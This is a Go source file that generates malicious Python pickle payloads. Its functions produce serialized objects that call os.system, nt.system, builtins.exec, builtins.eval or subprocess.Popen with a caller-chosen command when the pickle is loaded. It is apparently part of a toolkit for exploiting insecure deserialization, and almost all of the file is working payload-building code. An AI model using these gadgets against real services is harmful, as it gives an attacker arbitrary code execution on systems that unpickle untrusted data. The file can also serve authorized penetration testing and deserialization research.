package pickle

import (
	"fmt"
	"unicode/utf8"
)

// encodeString validates s as a Python string and encodes it as a
// BINUNICODE fragment. field names the logical parameter in the error
// message (for example "command" or "argv[0]").
func encodeString(field, s string) (Fragment, error) {
	if !utf8.ValidString(s) {
		return nil, fmt.Errorf("cannot encode %s as BINUNICODE: invalid UTF-8", field)
	}
	frag, ok := Str(s)
	if !ok {
		return nil, fmt.Errorf("cannot encode %s as BINUNICODE: exceeds 4-byte length cap", field)
	}

	return frag, nil
}

// encodeGlobalName validates a GLOBAL module/attr name. Newlines are
// rejected because GLOBAL uses '\n' as its field terminator.
func encodeGlobalName(field, s string) error {
	if !utf8.ValidString(s) {
		return fmt.Errorf("cannot encode %s as GLOBAL: invalid UTF-8", field)
	}
	for i := 0; i < len(s); i++ {
		if s[i] == '\n' {
			return fmt.Errorf("cannot encode %s as GLOBAL: contains newline", field)
		}
	}

	return nil
}

// CreateOSSystem builds a pickle that runs os.system(cmd) on unpickle.
// Uses "posix" as CPython does on POSIX hosts. Use CreateNTSystem for
// Windows. Returns an error if cmd is not valid UTF-8 or is too long
// to encode as a BINUNICODE string.
func CreateOSSystem(cmd string) ([]byte, error) {
	arg, err := encodeString("command", cmd)
	if err != nil {
		return nil, fmt.Errorf("pickle: os.system gadget: %w", err)
	}

	module, attr := presetModuleAttr(gadgetOSSystem)

	return Dump(Call(module, attr, arg)), nil
}

// CreateNTSystem is the Windows-equivalent of CreateOSSystem.
func CreateNTSystem(cmd string) ([]byte, error) {
	arg, err := encodeString("command", cmd)
	if err != nil {
		return nil, fmt.Errorf("pickle: nt.system gadget: %w", err)
	}

	module, attr := presetModuleAttr(gadgetNTSystem)

	return Dump(Call(module, attr, arg)), nil
}

// CreateExec builds a pickle that runs builtins.exec(code).
func CreateExec(code string) ([]byte, error) {
	arg, err := encodeString("code", code)
	if err != nil {
		return nil, fmt.Errorf("pickle: builtins.exec gadget: %w", err)
	}

	module, attr := presetModuleAttr(gadgetExec)

	return Dump(Call(module, attr, arg)), nil
}

// CreateEval builds a pickle that runs builtins.eval(expr). For
// statements use CreateExec.
func CreateEval(expr string) ([]byte, error) {
	arg, err := encodeString("expression", expr)
	if err != nil {
		return nil, fmt.Errorf("pickle: builtins.eval gadget: %w", err)
	}

	module, attr := presetModuleAttr(gadgetEval)

	return Dump(Call(module, attr, arg)), nil
}

// CreateSubprocessPopen builds a pickle that calls subprocess.Popen(argv)
// with argv as a Python list of strings. Returns an error if any
// argument is not valid UTF-8 or is too long to encode as BINUNICODE.
func CreateSubprocessPopen(argv []string) ([]byte, error) {
	frags := make([]Fragment, len(argv))
	for i, s := range argv {
		f, err := encodeString(fmt.Sprintf("argv[%d]", i), s)
		if err != nil {
			return nil, fmt.Errorf("pickle: subprocess.Popen gadget: %w", err)
		}
		frags[i] = f
	}

	module, attr := presetModuleAttr(gadgetPopen)

	return Dump(Call(module, attr, ListOf(frags...))), nil
}
